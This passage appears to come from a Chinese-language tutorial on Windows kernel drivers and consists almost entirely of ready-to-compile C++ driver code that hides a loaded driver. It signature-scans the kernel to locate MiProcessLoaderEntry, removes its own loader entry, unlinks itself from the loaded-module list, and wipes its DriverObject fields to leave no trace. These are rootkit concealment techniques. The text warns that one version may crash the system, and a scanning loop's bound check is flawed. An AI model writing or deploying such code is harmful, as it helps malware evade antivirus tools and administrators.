        if (memcmp((VOID*)StartAddress, MmUnloadSystemImage_Code,strlen(MmUnloadSystemImage_Code)) == 0){
            // 跳过call之前的指令
            StartAddress += strlen(MmUnloadSystemImage_Code);
            // 取出 MiUnloadSystemImage地址
            MiUnloadSystemImageAddress = *(LONG*)StartAddress + StartAddress +4;
            break;
        }
        ++StartAddress;
    }
    if (MiUnloadSystemImageAddress != 0)
        return MiUnloadSystemImageAddress;
    return 0;
}
// 特征定位 MiProcessLoaderEntry
MiProcessLoaderEntry GetMiProcessLoaderEntry(ULONG64 StartAddress){
    if (StartAddress == 0)
        return NULL;
    while (StartAddress < StartAddress + 0x600){
        // 操作数MiProcessLoaderEntry内存地址是动态变化的
        /*
        kd> uf MiUnloadSystemImage
        fffff801`377fed19 33d2      xor   edx,edx
        fffff801`377fed1b 488bcb     mov   rcx,rbx
        fffff801`377fed1e e84162b4ff   call  nt!MiProcessLoaderEntry
        (fffff801`37344f64)
        fffff801`377fed23 8b05d756f7ff  mov   eax,dword ptr [nt!PerfGlobalGroupMask (fffff801`37774400)]
        fffff801`377fed29 a804      test  al,4
        fffff801`377fed2b 7440      je
        nt!MiUnloadSystemImage+0x3ed (fffff801`377fed6d) Branch
        E8 call | 8B 05 mov eax
        */
        // fffff801`377fed1e  | fffff801`377fed23
        // 判断特征 0xE8(call) | 0x8B 0x05(mov eax)
        if (*(UCHAR*)StartAddress == 0xE8 && *(UCHAR*)(StartAddress + 5) ==0x8B && *(UCHAR*)(StartAddress + 6) == 0x05){
            // 跳过一个字节call的E8
            StartAddress++;
            // StartAddress + 1 + 4
            return (MiProcessLoaderEntry)(*(LONG*)StartAddress + StartAddress +4);
        }
        ++StartAddress;
    }
    return NULL;
}
VOID UnDriver(PDRIVER_OBJECT driver){
}
NTSTATUS DriverEntry(IN PDRIVER_OBJECT Driver, PUNICODE_STRING RegistryPath){
    ULONG64 MiUnloadSystemImageAddress = GetMiUnloadSystemImageAddress();
    DbgPrint("MiUnloadSystemImageAddress = %p \n", MiUnloadSystemImageAddress);
    MiProcessLoaderEntry MiProcessLoaderEntryAddress =GetMiProcessLoaderEntry(MiUnloadSystemImageAddress);
    DbgPrint("MiProcessLoaderEntryAddress = %p \n",(ULONG64)MiProcessLoaderEntryAddress);
    Driver->DriverUnload = UnDriver;
    return STATUS_SUCCESS;
}
```

然后直接破坏掉自身驱动的入口地址等，可实现自身隐藏：

```c++
#include <ntddk.h>
#include <ntstrsafe.h>
typedef NTSTATUS(*NTQUERYSYSTEMINFORMATION)(
    IN ULONG SystemInformationClass,
    OUT PVOID  SystemInformation,
    IN ULONG_PTR   SystemInformationLength,
    OUT PULONG_PTR  ReturnLength OPTIONAL
);
NTSYSAPI NTSTATUS NTAPI ObReferenceObjectByName(
    __in PUNICODE_STRING ObjectName,
    __in ULONG Attributes,
    __in_opt PACCESS_STATE AccessState,
    __in_opt ACCESS_MASK DesiredAccess,
    __in POBJECT_TYPE ObjectType,
    __in KPROCESSOR_MODE AccessMode,
    __inout_opt PVOID ParseContext,
    __out PVOID* Object
);
typedef struct _SYSTEM_MODULE_INFORMATION{
    HANDLE Section;
    PVOID MappedBase;
    PVOID Base;
    ULONG Size;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT PathLength;
    CHAR ImageName[256];
} SYSTEM_MODULE_INFORMATION, * PSYSTEM_MODULE_INFORMATION;
typedef struct _LDR_DATA_TABLE_ENTRY{
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID    DllBase;
    PVOID    EntryPoint;
}LDR_DATA_TABLE_ENTRY, * PLDR_DATA_TABLE_ENTRY;
extern POBJECT_TYPE* IoDriverObjectType;
typedef NTSTATUS(__fastcall* MiProcessLoaderEntry)(PVOID pDriverSection, BOOLEAN bLoad);
ULONG64 MiUnloadSystemImageAddress = 0;
// 取出指定函数地址
PVOID GetProcAddress(WCHAR* FuncName){
    UNICODE_STRING u_FuncName = { 0 };
    PVOID ref = NULL;
    RtlInitUnicodeString(&u_FuncName, FuncName);
    ref = MmGetSystemRoutineAddress(&u_FuncName);
    if (ref != NULL)
        return ref;
    return ref;
}
// 特征定位 MiUnloadSystemImage
ULONG64 GetMiUnloadSystemImageAddress(){
    CHAR MmUnloadSystemImage_Code[] ="\x83\xCA\xFF\x48\x8B\xCF\x48\x8B\xD8\xE8";
    ULONG_PTR MmUnloadSystemImageAddress = 0;
    ULONG_PTR MiUnloadSystemImageAddress = 0;
    ULONG_PTR StartAddress = 0;
    MmUnloadSystemImageAddress =(ULONG_PTR)GetProcAddress(L"MmUnloadSystemImage");
    if (MmUnloadSystemImageAddress == 0)
        return 0;
    // 在MmUnloadSystemImage中搜索特征码寻找MiUnloadSystemImage
    StartAddress = MmUnloadSystemImageAddress;
    while (StartAddress < MmUnloadSystemImageAddress + 0x500){
        if (memcmp((VOID*)StartAddress, MmUnloadSystemImage_Code,strlen(MmUnloadSystemImage_Code)) == 0){
            StartAddress += strlen(MmUnloadSystemImage_Code);
            MiUnloadSystemImageAddress = *(LONG*)StartAddress + StartAddress + 4;
            break;
        }
        ++StartAddress;
    }
    if (MiUnloadSystemImageAddress != 0)
        return MiUnloadSystemImageAddress;
    return 0;
}
// 特征定位 MiProcessLoaderEntry
MiProcessLoaderEntry GetMiProcessLoaderEntry(ULONG64 StartAddress){
    if (StartAddress == 0)
        return NULL;
    while (StartAddress < StartAddress + 0x600){
        if (*(UCHAR*)StartAddress == 0xE8 && *(UCHAR*)(StartAddress + 5) == 0x8B &&*(UCHAR*)(StartAddress + 6) == 0x05){
            StartAddress++;
            return (MiProcessLoaderEntry)(*(LONG*)StartAddress + StartAddress + 4);
        }
        ++StartAddress;
    }
    return NULL;
}
// 根据驱动名获取驱动对象
BOOLEAN GetDriverObjectByName(PDRIVER_OBJECT* DriverObject, WCHAR* DriverName){
    PDRIVER_OBJECT TempObject = NULL;
    UNICODE_STRING u_DriverName = { 0 };
    NTSTATUS Status = STATUS_UNSUCCESSFUL;
    RtlInitUnicodeString(&u_DriverName, DriverName);
    Status = ObReferenceObjectByName(&u_DriverName, OBJ_CASE_INSENSITIVE, NULL,0, *IoDriverObjectType, KernelMode, NULL, &TempObject);
    if (!NT_SUCCESS(Status)){
        *DriverObject = NULL;
        return FALSE;
    }
    *DriverObject = TempObject;
    return TRUE;
}
BOOLEAN SupportSEH(PDRIVER_OBJECT DriverObject){
    PDRIVER_OBJECT Object = NULL;
    PLDR_DATA_TABLE_ENTRY LdrEntry = NULL;
    GetDriverObjectByName(&Object, L"\\Driver\\tdx");
    if (Object == NULL)
        return FALSE;
    // 将获取到的驱动对象节点赋值给自身LDR
    LdrEntry = (PLDR_DATA_TABLE_ENTRY)DriverObject->DriverSection;
    LdrEntry->DllBase = Object->DriverStart;
    ObDereferenceObject(Object);
    return TRUE;
}
VOID InitInLoadOrderLinks(PLDR_DATA_TABLE_ENTRY LdrEntry){
    InitializeListHead(&LdrEntry->InLoadOrderLinks);
    InitializeListHead(&LdrEntry->InMemoryOrderLinks);
}
VOID Reinitialize(PDRIVER_OBJECT DriverObject, PVOID Context, ULONG Count){
    MiProcessLoaderEntry m_MiProcessLoaderEntry = NULL;
    ULONG* p = NULL;
    m_MiProcessLoaderEntry =GetMiProcessLoaderEntry(MiUnloadSystemImageAddress);
    if (m_MiProcessLoaderEntry == NULL)
        return;
    SupportSEH(DriverObject);
    m_MiProcessLoaderEntry(DriverObject->DriverSection, 0);
    InitInLoadOrderLinks((PLDR_DATA_TABLE_ENTRY)DriverObject->DriverSection);
    // 破坏驱动对象特征
    DriverObject->DriverSection = NULL;
    DriverObject->DriverStart = NULL;
    DriverObject->DriverSize = 0;
    DriverObject->DriverUnload = NULL;
    DriverObject->DriverInit = NULL;
    DriverObject->DeviceObject = NULL;
}
VOID UnDriver(PDRIVER_OBJECT driver){
}
NTSTATUS DriverEntry(IN PDRIVER_OBJECT Driver, PUNICODE_STRING RegistryPath){
    MiUnloadSystemImageAddress = GetMiUnloadSystemImageAddress();
    MiProcessLoaderEntry MiProcessLoaderEntryAddress =GetMiProcessLoaderEntry(MiUnloadSystemImageAddress);
    // 无痕隐藏
    IoRegisterDriverReinitialization(Driver, Reinitialize, NULL);
    Driver->DriverUnload = UnDriver;
    return STATUS_SUCCESS;
}
```

上述方法可能导致蓝屏，还可用这种方法：

```c++
#include <ntifs.h>
HANDLE hThread;
VOID ThreadRun(PVOID StartContext){
    LARGE_INTEGER times;
    PDRIVER_OBJECT pDriverObject;
    // 等待3秒 单位是纳秒
    times.QuadPart = -30 * 1000 * 1000;
    KeDelayExecutionThread(KernelMode, FALSE, &times);
    pDriverObject = (PDRIVER_OBJECT)StartContext;
    // 修改模块信息
    pDriverObject->DriverSize = 0;
    pDriverObject->DriverSection = NULL;
    pDriverObject->DriverExtension = NULL;
    pDriverObject->DriverStart = NULL;
    pDriverObject->DriverInit = NULL;
    pDriverObject->FastIoDispatch = NULL;
    pDriverObject->DriverStartIo = NULL;
    ZwClose(hThread);
}
VOID UnDriver(PDRIVER_OBJECT driver){
}
NTSTATUS DriverEntry(IN PDRIVER_OBJECT Driver, PUNICODE_STRING RegistryPath){
    PLIST_ENTRY pModuleList;
    pModuleList = Driver->DriverSection;
    // 前一个模块的Flink=本模块的Flink
    pModuleList->Blink->Flink = pModuleList->Flink;
    // 前一个模块的Blink=本模块的Blink
    pModuleList->Flink->Blink = pModuleList->Blink;
    PsCreateSystemThread(&hThread, GENERIC_ALL, NULL, NULL, NULL, ThreadRun,Driver);
    Driver->DriverUnload = UnDriver;
    return STATUS_SUCCESS;
}
```
